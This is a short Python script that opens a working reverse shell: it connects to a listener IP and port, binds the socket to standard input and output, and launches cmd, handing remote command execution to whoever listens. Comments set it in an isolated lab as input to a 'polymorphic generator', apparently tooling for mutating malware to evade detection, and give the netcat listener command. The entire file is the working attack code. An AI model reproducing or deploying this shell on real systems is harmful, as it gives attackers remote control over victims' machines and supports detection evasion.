# Reverse shell used to test the polymorphic generator.
# Change HOST and PORT to the listener on the isolated lab network.
#   Attacker/listener: nc -lvnp 4444
#   HOST = Host-Only adapter IP of the listener machine (not 127.0.0.1).
import socket, subprocess, os

HOST = "192.168.56.1"   # <-- CHANGE ME (listener IP on the Host-Only network)
PORT = 4444             # <-- CHANGE ME (same port as the listener)

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((HOST, PORT))
os.dup2(s.fileno(), 0)
os.dup2(s.fileno(), 1)
os.dup2(s.fileno(), 2)
subprocess.call(["cmd"])
